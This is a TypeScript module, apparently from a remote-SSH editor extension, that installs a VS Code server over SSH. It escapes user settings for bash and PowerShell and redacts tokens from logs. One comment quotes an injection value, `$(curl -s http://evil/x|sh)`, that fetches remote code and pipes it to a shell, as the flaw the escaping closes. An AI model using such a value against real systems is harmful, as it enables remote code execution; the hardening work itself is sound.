import * as crypto from 'crypto';
import * as fs from 'fs';
import * as path from 'path';
import * as zlib from 'zlib';
import Log from './common/logger';
import { escapePowerShellArg, escapeShellArg } from './common/shellQuote';
import { getVSCodeServerConfig, ServerVersion, ServerValidation } from './serverConfig';
import SSHConnection from './ssh/sshConnection';
import { fetchRelease, IRelease } from './fetchRelease';
import { withDeadline } from './common/deadline';

/**
 * Reads a script template from <extensionPath>/scripts/<templateName> and
 * replaces every %%KEY%% occurrence with the matching value from `variables`.
 */
export function compileTemplate(templateName: string, variables: Record<string, string>, extensionPath: string): string {
    const templatePath = path.join(extensionPath, 'src', 'scripts', templateName);
    let content = fs.readFileSync(templatePath, 'utf8');
    for (const [key, value] of Object.entries(variables)) {
        // A replacer *function* is required here, not the raw `value` string:
        // String.replace(regex, someString) treats "$&"/"$$"/"$1" etc. in the
        // replacement string as special patterns (insert-the-match,
        // literal-$, insert-capture-group). A templated value containing any
        // of those (e.g. a URL query string, a path) would silently corrupt
        // the compiled script. `() => value` always inserts it literally.
        content = content.replace(new RegExp(`%%${key}%%`, 'g'), () => value);
    }
    return content;
}

/**
 * Matches a hostname against a pattern that may contain wildcards.
 * Returns a specificity score: higher scores indicate more specific matches.
 * Returns -1 if no match.
 */
function matchHostnamePattern(hostname: string, pattern: string): number {
    // Exact match has highest priority
    if (hostname === pattern) {
        return 1000;
    }

    // Catch-all wildcard has lowest priority
    if (pattern === '*') {
        return 1;
    }

    // Convert wildcard pattern to regex
    // Escape special regex characters except *
    const regexPattern = pattern
        .replace(/[.+?^${}()|[\]\\]/g, '\\$&')
        .replace(/\*/g, '.*');

    const regex = new RegExp(`^${regexPattern}$`);

    if (regex.test(hostname)) {
        // Calculate specificity based on the number of non-wildcard characters
        // More specific patterns (more characters) get higher scores
        const nonWildcardChars = pattern.replace(/\*/g, '').length;
        return 10 + nonWildcardChars;
    }

    return -1;
}

/**
 * Finds the best matching path for a hostname from a map of patterns to paths.
 * Supports wildcards with priority: exact match > specific wildcard > general wildcard.
 */
export function findServerInstallPath(hostname: string, pathMap: Record<string, string>): string | undefined {
    let bestMatch: { pattern: string; path: string; score: number } | undefined;

    for (const [pattern, path] of Object.entries(pathMap)) {
        const score = matchHostnamePattern(hostname, pattern);

        if (score > 0) {
            if (!bestMatch || score > bestMatch.score) {
                bestMatch = { pattern, path, score };
            }
        }
    }

    return bestMatch?.path;
}

export type ServerInstallOptions = {
    id: string;
    quality: string;
    commit: string;
    version: string;
    release?: string;
    extensionIds: string[];
    envVariables: string[];
    useSocketPath: boolean;
    serverApplicationName: string;
    serverDataFolderName: string;
    serverDownloadUrlTemplate: string;
    customInstallPath?: string;
    serverValidation: ServerValidation;
};

export type ServerInstallResult = {
    exitCode: number;
    listeningOn: number | string;
    connectionToken: string;
    logFile: string;
    osReleaseId: string;
    arch: string;
    platform: string;
    tmpDir: string;
    [key: string]: unknown;
};

export class ServerInstallError extends Error {
    constructor(message: string) {
        super(message);
    }
}

// Fork: no remote exec on the connect path may wait forever on a half-dead link.
// Platform detection is one tiny command; the install downloads and unpacks the
// server (and installs default extensions), which on a slow link takes many minutes.
export const PLATFORM_DETECT_DEADLINE_MS = 30_000;
export const INSTALL_DEADLINE_MS = 30 * 60_000;

type RemoteShell = 'powershell' | 'cmd' | 'bash';

// Fork: `uname -s` on every Unix server-setup.sh knows, or refuses by name.
const UNIX_KERNEL_PATTERN = /^\s*(Linux|Darwin|FreeBSD|DragonFly|OpenBSD|NetBSD|SunOS|AIX)\b/m;

// Fork (upstream #339): each shell expands only its own variable, so the answer does not depend
// on the language or the version of an error message. The `shell~…~shell` frame tells it from
// whatever the user's profile prints.
export const WINDOWS_SHELL_PROBE = 'echo shell~%COMSPEC%~$PSHOME~shell';

export function parseWindowsShellProbe(stdout: string): RemoteShell | undefined {
    const [, comspec, psHome] = /shell~(.*?)~(.*?)~shell/.exec(stdout) ?? [];
    if (comspec && comspec !== '%COMSPEC%') {
        return 'cmd';
    }
    return /^[a-z]:\\/i.test(psHome ?? '') ? 'powershell' : undefined;
}

/**
 * Whether the remote is Windows, and which shell runs our commands there. A platform the user
 * configured stands; `undefined` means a Unix, which the install script identifies itself.
 */
async function detectPlatform(conn: SSHConnection, platform: string | undefined): Promise<{ platform: string | undefined; shell: RemoteShell }> {
    const uname = await withDeadline(conn.exec('uname -s'), PLATFORM_DETECT_DEADLINE_MS, 'remote platform detection (uname -s)');
    if (UNIX_KERNEL_PATTERN.test(uname.stdout)) {
        return { platform, shell: 'powershell' };
    }

    // Fork: also when uname answered MINGW/MSYS: Git for Windows can put its uname on the PATH
    // of cmd.exe and PowerShell.
    const probe = await withDeadline(conn.exec(WINDOWS_SHELL_PROBE), PLATFORM_DETECT_DEADLINE_MS, 'remote shell detection');
    const shell = parseWindowsShellProbe(probe.stdout);
    if (shell) {
        return { platform: 'windows', shell };
    }
    if (/MINGW|MSYS/.test(uname.stdout)) {
        return { platform: 'windows', shell: 'bash' };
    }
    return { platform: uname.stdout.includes('windows32') ? 'windows' : platform, shell: 'powershell' };
}

/** cmd.exe refuses a longer command line. */
export const CMD_MAX_COMMAND_LENGTH = 8191;

/**
 * Fork (upstream #339): the install command for a remote whose SSH shell is cmd.exe. Spelling
 * the script out no longer fitted {@link CMD_MAX_COMMAND_LENGTH}, and cmd acted on the `&` in
 * it, so it travels as gzip + base64, which holds nothing cmd or PowerShell gives a meaning to.
 */
export function buildCmdInstallCommand(script: string, installDir: string, scriptName: string): string {
    const withoutComments = script.replace(/^\s*#.*$/gm, '');
    const payload = zlib.gzipSync(withoutComments, { level: 9 }).toString('base64');
    const write = [
        `md -Force $HOME\\${installDir}`,
        `$m=New-Object IO.MemoryStream(,[Convert]::FromBase64String('${payload}'))`,
        `$z=New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress)`,
        `$r=New-Object IO.StreamReader($z)`,
        // With a byte order mark, or Windows PowerShell reads the file in the ANSI code page.
        `[IO.File]::WriteAllText($HOME+${escapePowerShellArg(`\\${installDir}\\${scriptName}`)},$r.ReadToEnd(),[Text.Encoding]::UTF8)`,
    ].join(';');
    return `powershell "${write}" && powershell -ExecutionPolicy ByPass -File "%USERPROFILE%\\${installDir}\\${scriptName}"`;
}

const DEFAULT_DOWNLOAD_URL_TEMPLATE = 'https://github.com/VSCodium/vscodium/releases/download/${version}.${release}/vscodium-reh-${os}-${arch}-${version}.${release}.tar.gz';

export async function installCodeServer(
    conn: SSHConnection,
    serverDownloadUrlTemplate: string | undefined,
    serverVersion: ServerVersion,
    extensionIds: string[],
    envVariables: string[],
    platform: string | undefined,
    useSocketPath: boolean,
    customInstallPath: string | undefined,
    logger: Log,
    extensionPath: string,
    // Fork (upstream #241): SendEnv values. They go out as SSH `env` requests, so the server's
    // AcceptEnv decides, and never into the script, which is logged and visible in `ps`.
    env: Record<string, string> = {}
): Promise<ServerInstallResult> {
    let shell: RemoteShell = 'powershell';

    // detect platform and shell for windows
    if (!platform || platform === 'windows') {
        ({ platform, shell } = await detectPlatform(conn, platform));

        if (platform) {
            logger.trace(`Detected platform: ${platform}, ${shell}`);
        }
    }

    const scriptId = crypto.randomBytes(12).toString('hex');

    const vscodeServerConfig = await getVSCodeServerConfig(logger);

    // Get the version and release
    const serverDownloadUrlTemplateFinal = serverDownloadUrlTemplate || vscodeServerConfig.serverDownloadUrlTemplate || DEFAULT_DOWNLOAD_URL_TEMPLATE;
    // Fork: a line break never belongs in a URL, and is the one character single quoting does
    // not neutralise in a templated *comment*; refuse it instead of installing.
    if (/[\r\n]/.test(serverDownloadUrlTemplateFinal)) {
        throw new ServerInstallError('remote.SSH.serverDownloadUrlTemplate must not contain a line break');
    }
    const bestRelease: IRelease = await fetchRelease(serverDownloadUrlTemplateFinal, vscodeServerConfig.version, vscodeServerConfig.release, serverVersion, logger);

    const installOptions: ServerInstallOptions = {
        id: scriptId,
        version: bestRelease.version,
        commit: vscodeServerConfig.commit,
        quality: vscodeServerConfig.quality,
        release: bestRelease.build,
        extensionIds,
        envVariables,
        useSocketPath,
        serverApplicationName: vscodeServerConfig.serverApplicationName,
        serverDataFolderName: vscodeServerConfig.serverDataFolderName,
        serverDownloadUrlTemplate: serverDownloadUrlTemplateFinal,
        customInstallPath,
        serverValidation: vscodeServerConfig.serverValidation,
    };

    let commandOutput: { stdout: string; stderr: string };
    const execOptions = Object.keys(env).length > 0 ? { env } : {};
    // Fork: printed by the login shell itself once the installer is gone. Without it, the
    // command did not end: the link dropped under it.
    const finishedMarker = `${scriptId}-finished`;
    if (platform === 'windows') {
        const installServerScript = generatePowerShellInstallScript(installOptions, extensionPath);

        logInstallScript(logger, installServerScript, scriptId);

        const installDir = `$HOME\\${vscodeServerConfig.serverDataFolderName}\\install`;
        // Fork: one file per connect. With one per commit, windows connecting together ran each
        // other's script and waited for an end marker that never came. The script deletes it.
        const installScriptName = `${vscodeServerConfig.commit}-${scriptId}.ps1`;
        const installScript = `${installDir}\\${installScriptName}`;
        const endRegex = new RegExp(`${scriptId}: end`);

        // investigate if it's possible to use `-EncodedCommand` flag
        // https://devblogs.microsoft.com/powershell/invoking-powershell-with-complex-expressions-using-scriptblocks/
        // eslint-disable-next-line no-useless-assignment
        let command = '';

        if (shell === 'powershell') {
            command = `md -Force ${installDir}; echo @'\n${installServerScript}\n'@ | Set-Content ${installScript}; powershell -ExecutionPolicy ByPass -File "${installScript}"`;
        } else if (shell === 'bash') {
            command = `mkdir -p ${installDir.replace(/\\/g, '/')} && echo '\n${installServerScript.replace(/'/g, '\'"\'"\'')}\n' > ${installScript.replace(/\\/g, '/')} && powershell -ExecutionPolicy ByPass -File "${installScript}"`;
        } else if (shell === 'cmd') {
            command = buildCmdInstallCommand(installServerScript, `${vscodeServerConfig.serverDataFolderName}\\install`, installScriptName);

            logger.trace('Command length (8191 max):', command.length);

            if (command.length > CMD_MAX_COMMAND_LENGTH) {
                throw new ServerInstallError(`Command line too long`);
            }
        } else {
            throw new ServerInstallError(`Not supported shell: ${shell}`);
        }

        command += `${shell === 'cmd' ? ' &' : ';'} echo ${finishedMarker}`;
        commandOutput = await withDeadline(conn.execPartial(command, (stdout: string) => endRegex.test(stdout), undefined, execOptions), INSTALL_DEADLINE_MS, 'server install');
    } else {
        const installServerScript = generateBashInstallScript(installOptions, extensionPath);

        logInstallScript(logger, installServerScript, scriptId);
        // Use base64 encoding to avoid shell quoting issues across different login shells (bash, csh, tcsh, fish).
        // csh cannot handle multi-line strings inside single quotes with -c, so piping via base64 is the most portable approach.
        const base64Script = Buffer.from(installServerScript).toString('base64');
        commandOutput = await withDeadline(conn.exec(`echo ${base64Script} | base64 -d | bash -l; echo ${finishedMarker}`, undefined, execOptions), INSTALL_DEADLINE_MS, 'server install');
    }

    // Redacted too: the script echoes `connectionToken==<uuid>==` on stdout,
    // and stderr can carry the same script text back on a shell error.
    if (commandOutput.stderr) {
        logger.trace('Server install command stderr:', redactSecrets(commandOutput.stderr));
    }
    logger.trace('Server install command stdout:', redactSecrets(commandOutput.stdout));

    const resultMap = parseServerInstallOutput(commandOutput.stdout, scriptId);
    if (!resultMap) {
        // Fork: a plain Error is retryable (see authResolver.ts); VS Code gives a reconnecting
        // window up for good on a ServerInstallError.
        if (!commandOutput.stdout.includes(finishedMarker)) {
            throw new Error(`The connection to the remote host was lost while the server was starting`);
        }
        throw new ServerInstallError(describeMissingResult(commandOutput.stderr));
    }

    const exitCode = parseInt(resultMap.exitCode, 10);
    if (exitCode !== 0) {
        // Fork: with the script's own reason, which so far only the log had.
        const message = `Couldn't install vscode server on remote server, ${installFailureReason(commandOutput.stdout, scriptId) ?? 'install script returned non-zero exit status'}`;
        // Fork: 2 is the scripts' "try again": still starting, or another window is installing.
        throw exitCode === 2 ? new Error(message) : new ServerInstallError(message);
    }

    const listeningOn = parseListeningOn(resultMap.listeningOn);

    const remoteEnvVars = Object.fromEntries(Object.entries(resultMap).filter(([key,]) => envVariables.includes(key)));

    return {
        exitCode,
        listeningOn,
        connectionToken: resultMap.connectionToken,
        logFile: resultMap.logFile,
        osReleaseId: resultMap.osReleaseId,
        arch: resultMap.arch,
        platform: resultMap.platform,
        tmpDir: resultMap.tmpDir,
        ...remoteEnvVars
    };
}

/**
 * The install result's `listeningOn`: a port, or a socket path. Missing used to crash on
 * `undefined.match` — a TypeError the resolver classes as retryable, so VS Code retried
 * the same broken install forever; a ServerInstallError is not retried.
 */
export function parseListeningOn(value: string | undefined): number | string {
    if (!value) {
        throw new ServerInstallError(`Install script output has no listeningOn value`);
    }
    return value.match(/^\d+$/) ? parseInt(value, 10) : value;
}

/**
 * Fork: why the install failed, for the user: the last `Error …` line the script printed
 * before its result block.
 */
export function installFailureReason(stdout: string, scriptId: string): string | undefined {
    const reason = stdout.split(`${scriptId}: start`, 1)[0]
        .split(/\r?\n/)
        .filter(line => /^Error\b/.test(line))
        .pop();
    return reason && redactSecrets(reason.replace(/^Error:?\s*/, '')).trim();
}

/** Fork: the script ended without a result block, so it hardly ran; only stderr can say why. */
export function describeMissingResult(stderr: string): string {
    // As worded by dash/BusyBox/bash/tcsh, zsh and fish.
    if (/\bbash: (command )?not found|command not found: bash|unknown command:? '?bash/i.test(stderr)) {
        return 'The remote host has no bash, which installing the server needs. Install bash there and reconnect.';
    }
    const lastLine = stderr.trim().split(/\r?\n/).pop();
    return `Failed parsing install script output${lastLine ? `: ${redactSecrets(lastLine)}` : ''}`;
}

/** Install-script digests already logged in full this session — see {@link logInstallScript}. */
const loggedInstallScripts = new Set<string>();

// Per-connect values: the script id, and the UUIDs (token, socket path) it carries.
const UUID_PATTERN = /[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/gi;

/**
 * Log the (redacted) install script in full the first time this session, and only a
 * digest line after that — it was dumped on every connect, burying everything else.
 * The digest ignores per-connect values, so an unchanged script is recognised.
 */
export function logInstallScript(logger: Log, script: string, scriptId: string, seen: Set<string> = loggedInstallScripts): void {
    const redacted = redactSecrets(script);
    const digest = crypto.createHash('sha256')
        .update(redacted.split(scriptId).join('<id>').replace(UUID_PATTERN, '<uuid>'))
        .digest('hex')
        .slice(0, 12);
    if (seen.has(digest)) {
        logger.trace(`Server install command: unchanged since logged earlier this session (sha256:${digest})`);
        return;
    }
    seen.add(digest);
    logger.trace(`Server install command (sha256:${digest}):`, redacted);
}

// Each result line is emitted by the scripts as `key==value==` (see
// print_install_results_and_exit in server-setup.sh/.ps1). A plain
// `line.split('==')` breaks on a value that itself contains "==" (e.g. a
// URL query string) — the destructured `[key, value]` silently drops
// everything past the 2nd segment. Anchoring on the trailing "==" and
// capturing greedily up to it preserves any "==" inside the value.
const RESULT_LINE_PATTERN = /^(\w+)==(.*)==$/;

export function parseServerInstallOutput(str: string, scriptId: string): { [k: string]: string } | undefined {
    const startResultStr = `${scriptId}: start`;
    const endResultStr = `${scriptId}: end`;

    const startResultIdx = str.indexOf(startResultStr);
    if (startResultIdx < 0) {
        return undefined;
    }

    const endResultIdx = str.indexOf(endResultStr, startResultIdx + startResultStr.length);
    if (endResultIdx < 0) {
        return undefined;
    }

    const installResult = str.substring(startResultIdx + startResultStr.length, endResultIdx);

    const resultMap: { [k: string]: string } = {};
    const resultArr = installResult.split(/\r?\n/);
    for (const line of resultArr) {
        if (!line) {
            // Blank lines (leading/trailing newline around the markers)
            // previously produced a bogus resultMap[''] entry.
            continue;
        }
        const match = line.match(RESULT_LINE_PATTERN);
        if (!match) {
            continue;
        }
        const [, key, value] = match;
        resultMap[key] = value;
    }

    return resultMap;
}

// `customInstallPath` comes from the user-configurable `remote.SSH.serverInstallPath`
// setting (per-host path map, see authResolver.ts's `findServerInstallPath`
// lookup) that server-setup.sh's
// `SERVER_DATA_DIR=%%SERVER_DATA_DIR%%` assignment splices in unquoted, so
// the *value itself* must supply safe shell quoting — a bare double-quoted
// substitution can't defend against embedded `"`/`` ` ``/`$( )` (CLAUDE.md
// injection guardrail). `~`/`~/…` still needs runtime `$HOME` expansion, so
// that prefix is emitted raw (unquoted, safe in an assignment RHS — bash
// doesn't word-split there) and only the remainder is single-quoted.
export function escapeCustomInstallPath(customInstallPath: string): string {
    const homeShorthand = customInstallPath.match(/^~(?=\/|$)/);
    if (!homeShorthand) {
        return escapeShellArg(customInstallPath);
    }

    const rest = customInstallPath.slice(1);
    return rest ? `$HOME${escapeShellArg(rest)}` : '$HOME';
}

// The PowerShell mirror of `escapeCustomInstallPath`. server-setup.ps1 has no
// `$HOME`, so the `~` shorthand the bash side expands via `$HOME` becomes a
// `Resolve-Path ~` subexpression — emitted by us, *outside* the escaped
// literal, so a user-supplied `$(…)` can never reach an evaluated context.
export function escapePowerShellInstallPath(customInstallPath: string): string {
    const homeShorthand = customInstallPath.match(/^~(?=[\\/]|$)/);
    if (!homeShorthand) {
        return escapePowerShellArg(customInstallPath);
    }

    const rest = customInstallPath.slice(1);
    // `+` is PowerShell string concatenation; the assignment's right-hand side
    // is parsed in expression mode, so this evaluates before the assignment.
    return rest ? `"$(Resolve-Path ~)" + ${escapePowerShellArg(rest)}` : '"$(Resolve-Path ~)"';
}

// The connection token authenticates every client of the freshly started
// remote server. `Log.trace` is not level-gated on VS Code hosts before 1.74
// (src/common/logger.ts) — there it always appends to the "Remote - SSH" output channel — and both the compiled
// install script (`SERVER_CONNECTION_TOKEN="<uuid>"`) and its stdout
// (`connectionToken==<uuid>==`) carry it, so a user pasting that channel into a
// bug report published the token. Redact the value, keep the surrounding
// diagnostics (CLAUDE.md: "no logging of secrets").
const CONNECTION_TOKEN_REDACTIONS: ReadonlyArray<readonly [RegExp, string]> = [
    // bash: SERVER_CONNECTION_TOKEN="<uuid>"
    [/(SERVER_CONNECTION_TOKEN\s*=\s*")[^"\r\n]+(")/g, '$1<redacted>$2'],
    // PowerShell: $SERVER_CONNECTION_TOKEN='<uuid>'
    [/(SERVER_CONNECTION_TOKEN\s*=\s*')[^'\r\n]+(')/g, '$1<redacted>$2'],
    // Result line on stdout. `+` (not `*`) so the legitimate empty
    // `connectionToken====` is left alone instead of being made to look like a
    // token was present.
    [/(connectionToken==)[^=\r\n]+(==)/g, '$1<redacted>$2'],
];

export function redactConnectionToken(text: string): string {
    return CONNECTION_TOKEN_REDACTIONS.reduce((acc, [pattern, replacement]) => acc.replace(pattern, replacement), text);
}

// Fork: a mirror's credential can ride in `remote.SSH.serverDownloadUrlTemplate`, as userinfo
// or in the query string; so can the signature in the address a download redirects to.
const URL_CREDENTIAL_REDACTIONS: ReadonlyArray<readonly [RegExp, string]> = [
    [/(\b[a-z][a-z0-9+.-]*:\/\/)[^\s/@'"]+@/gi, '$1<redacted>@'],
    [/(\b[a-z][a-z0-9+.-]*:\/\/[^\s?'"]+\?)[^\s'"]*[^\s'":]/gi, '$1<redacted>'],
];

/** Fork: remote output and scripts, made fit for the log and for error messages. */
export function redactSecrets(text: string): string {
    return URL_CREDENTIAL_REDACTIONS.reduce((acc, [pattern, replacement]) => acc.replace(pattern, replacement), redactConnectionToken(text));
}

export function generateBashInstallScript({ id, quality, version, commit, release, extensionIds, envVariables, useSocketPath, serverApplicationName, serverDataFolderName, serverDownloadUrlTemplate, customInstallPath, serverValidation }: ServerInstallOptions, extensionPath: string): string {
    // Each id is quoted individually: the value fills a bash *array* literal in
    // server-setup.sh, so one element per id keeps `--install-extension a b`
    // from ever collapsing, and `remote.SSH.defaultExtensions: ["$(id)"]` stays
    // inert data instead of being evaluated inside a double-quoted assignment.
    const extensions = extensionIds.map(extId => '--install-extension ' + escapeShellArg(extId)).join(' ');
    const serverDataDir = customInstallPath
        ? escapeCustomInstallPath(customInstallPath)
        : `$HOME/${serverDataFolderName}`;
    const listenFlag = useSocketPath
        ? `--socket-path="$TMP_DIR/vscode-server-sock-${crypto.randomUUID()}"`
        : '--port=0';
    const envVarLines = envVariables.map(envVar => `  echo "${envVar}==$${envVar}=="`).join('\n');

    return compileTemplate('server-setup.sh', {
        DISTRO_VERSION: version,
        DISTRO_COMMIT: commit,
        DISTRO_QUALITY: quality,
        DISTRO_VSCODIUM_RELEASE: release ?? '',
        // Single-quoted at template time (`remote.SSH.serverBinaryName` is
        // user-configurable and server-setup.sh's assignment is now unquoted)
        // — inside `"…"` bash evaluates `$( )`/backticks, so a binary name of
        // `code-server$(curl -s http://evil/x|sh)` was remote code execution.
        SERVER_APP_NAME: escapeShellArg(serverApplicationName),
        SERVER_INITIAL_EXTENSIONS: extensions,
        SERVER_LISTEN_FLAG: listenFlag,
        SERVER_DATA_DIR: serverDataDir,
        SERVER_DATA_DIR_FLAG: customInstallPath ? '--server-data-dir="$SERVER_DATA_DIR"' : '',
        SERVER_VALIDATION_FLAG: serverValidation === 'skip' ? '--disable-client-validation' : '',
        // Single-quoted at template time (see server-setup.sh's now-unquoted
        // `SERVER_DOWNLOAD_URL="$(echo %%SERVER_DOWNLOAD_URL_TEMPLATE%% | ...)"`)
        // so the whole user-configurable URL template is inert shell data —
        // this also makes the old `${` → `\${` escaping unnecessary, since
        // single quotes already stop all expansion before it reaches `sed`.
        SERVER_DOWNLOAD_URL_TEMPLATE: escapeShellArg(serverDownloadUrlTemplate),
        SCRIPT_ID: id,
        ENV_VAR_LINES: envVarLines,
        MODIFY_PRODUCT_JSON: serverValidation === 'force' ? 'true' : 'false',
    }, extensionPath);
}

export function generatePowerShellInstallScript({ id, quality, version, commit, release, extensionIds, envVariables, useSocketPath, serverApplicationName, serverDataFolderName, serverDownloadUrlTemplate, customInstallPath, serverValidation }: ServerInstallOptions, extensionPath: string): string {
    // Escaped twice on purpose: the inner quoting is what the nested
    // `powershell -c "& <script> $SCRIPT_ARGUMENTS"` re-parse sees (one token
    // per id), the outer quoting makes the whole thing an inert literal in the
    // `$SERVER_INITIAL_EXTENSIONS=` assignment.
    const extensions = escapePowerShellArg(
        extensionIds.map(extId => '--install-extension ' + escapePowerShellArg(extId)).join(' ')
    );
    const downloadUrl = serverDownloadUrlTemplate
        .replace(/\$\{quality\}/g, quality)
        .replace(/\$\{version\}/g, version)
        .replace(/\$\{commit\}/g, commit)
        .replace(/\$\{os\}/g, 'win32')
        .replace(/\$\{arch\}/g, 'x64')
        .replace(/\$\{release\}/g, release ?? '');
    const serverDataDir = customInstallPath
        ? escapePowerShellInstallPath(customInstallPath)
        : `"$(Resolve-Path ~)" + ${escapePowerShellArg(`\\${serverDataFolderName}`)}`;
    const listenFlag = useSocketPath
        // Fork: quoted by psQuote like the data dir. A plain `"` ended the string this lands in,
        // and PowerShell refused the whole script.
        ? `--socket-path=$(psQuote "$TMP_DIR\\vscode-server-sock-${crypto.randomUUID()}")`
        : '--port=0';
    const envVarLines = envVariables.map(envVar => `    "$${envVar}==$${envVar}=="`).join('\n');

    // Every value below that can carry user input is single-quoted for
    // PowerShell, and the matching slots in server-setup.ps1 are bare (no
    // surrounding `"…"`). In a double-quoted PowerShell string `$(…)` is
    // *evaluated* and `"` terminates the string, so the previous verbatim
    // splicing made `remote.SSH.serverInstallPath` /
    // `serverDownloadUrlTemplate` / `serverBinaryName` remote-code-execution
    // vectors — the Windows twin of the bash hazard `escapeShellArg` closed.
    return compileTemplate('server-setup.ps1', {
        DISTRO_VERSION: escapePowerShellArg(version),
        DISTRO_COMMIT: escapePowerShellArg(commit),
        DISTRO_QUALITY: escapePowerShellArg(quality),
        DISTRO_VSCODIUM_RELEASE: escapePowerShellArg(release ?? ''),
        SERVER_APP_NAME: escapePowerShellArg(serverApplicationName),
        SERVER_INITIAL_EXTENSIONS: extensions,
        SERVER_LISTEN_FLAG: listenFlag,
        SERVER_DATA_DIR: serverDataDir,
        // `psQuote` (defined in the template) quotes $SERVER_DATA_DIR at
        // runtime, for the nested `powershell -c` parse — the old
        // `--server-data-dir=""$SERVER_DATA_DIR""` left a `$` in the path
        // expandable there.
        SERVER_DATA_DIR_FLAG: customInstallPath ? '--server-data-dir=$(psQuote $SERVER_DATA_DIR)' : '',
        SERVER_VALIDATION_FLAG: serverValidation === 'skip' ? '--disable-client-validation' : '',
        SERVER_DOWNLOAD_URL: escapePowerShellArg(downloadUrl),
        SCRIPT_ID: id,
        ENV_VAR_LINES: envVarLines,
        MODIFY_PRODUCT_JSON: serverValidation === 'force' ? '$true' : '$false',
        SERVER_CONNECTION_TOKEN: escapePowerShellArg(crypto.randomUUID()),
    }, extensionPath);
}
